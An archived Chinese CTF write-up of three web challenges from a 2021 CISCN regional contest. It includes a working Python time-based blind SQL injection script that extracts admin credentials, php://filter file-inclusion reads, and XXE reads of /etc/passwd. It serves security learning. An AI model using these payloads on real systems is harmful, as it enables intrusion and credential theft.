---
title: 2021年东北赛区ciscn分区赛wp
author: Jesen
blog_name: Jesen's Blog
blog_url: https://jesen.ddwhm.com/
source_url: https://jesen.ddwhm.com/2021/06/17/ciscn-northeast.html
published_at: '2021-06-17'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Jesen
- Jesen's Blog
- ctf
- writeups
- web
- 渗透
- 渗透测试
- wp
- ciscn
summary: '简单的注入简单的测试之后： 1a''/**/or/**/IF(0,SLEEP(5),1)%23 可以进行时间盲注那么直接跑脚本: 1234567891011121314151617181920212223242526272829303132333435363738394041import
  requestsimport b...'
license: 版权归原作者所有
content_hash: sha256:db4e55cf4263a99fe8b5d9a7645a058acd3fd519fc327c72d894967737994f44
---

> **原文标题**：2021年东北赛区ciscn分区赛wp
> **作者 / 博客**：Jesen（[Jesen's Blog](https://jesen.ddwhm.com/)）
> **原文链接**：<https://jesen.ddwhm.com/2021/06/17/ciscn-northeast.html>
> **发布日期**：2021-06-17 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### 简单的注入

简单的测试之后：

```
a'/**/or/**/IF(0,SLEEP(5),1)%23
```

可以进行时间盲注
那么直接跑脚本:

```
import requests
import base64
import sys
import string
import hashlib
import io
import time
​
sys.stdout = io.TextIOWrapper(sys.stdout.buffer,encoding='utf8')        #改变标准输出的默认编码,否则s.text不能输出
ss = ""
x = string.printable
​
url = "http://10.3.120.24/?c=UserLogin&f=login"
​
​
payload={
    "username":"",
    "password":"123"
}
#测试
# r=requests.post(url,data=payload)
# print(r.text)
​
for i in range(1,60):
    for j in x:
        #payload["username"]=("123'/**/and/**/1=(ascii(substr((select(group_concat(table_name))from(information_schema.tables)where(table_schema=database())),%s,1))=%s)=1%23")%(str(i),ord(j))
        #payload["username"]=("a'/**/or/**/IF(substr(database(),{},1)='{}',sleep(5),1)#").format(str(i),str(j))
        #payload["username"]=("a'/**/or/**/IF((ascii(substr((select(group_concat(table_name))from(information_schema.tables)where(table_schema=database())),{},1))={}),sleep(5),0)#").format(str(i),ord(j))
        #table : user
        #payload["username"]=("a'/**/or/**/IF((ascii(substr((select(group_concat(column_name))from(information_schema.columns)where(table_name='user')),%s,1))=%s),sleep(5),0)#")%(str(i),ord(j))
        payload["username"]=("a'/**/or/**/IF((ascii(substr((select(group_concat(username,password))from(user)),%s,1))=%s),sleep(5),0)#")%(str(i),ord(j))
        # admin Admin@12999...
        #print(payload)
        try:
            r = requests.post(url=url,data=payload,timeout=3)
            print( r.text)
        except requests.exceptions.Timeout as e:
            ss += j
            print(ss)
            break
​
```

最后得到表：user，列名：userid,username,password,
然后再提取数据，得到用户名admin密码Admin@12999…

登录后得到flag：`flag{ba4oy6nwovvkz8fdxjz90geghdpstywu}`

### Be_Careful

从`http://10.3.120.25/index.php?file=1.php`很容易看出是文件包含

伪协议读index.php源码，发现提示real_flag.php

同样提取real_flag.php的源码

发现只需要把69563214562转为十六进制即可绕过，

即访问：`?a=0x10324a6ae2`得到flag

`flag{ny2w6iezylnlamxfijufowhcpevjqdzd}`

### flagin

从post给dolongin.php的数据可以看到是xml格式的

那么自然想到利用xxe读文件

起初试了一下读取/etc/passwd，可以读到。

同样试了读取/flag，没有内容，

读/flag.txt提示姿势不对。

最后通过php伪协议读flag.txt文件

`php://filter/read=convert.base64-encode/resource=/flag.txt`

成功读到，解码后得到flag

### 吐槽

吐槽一下Console的那个guest/guest弱口令：对不起，是我字典不够强，不够充分，我太菜了。
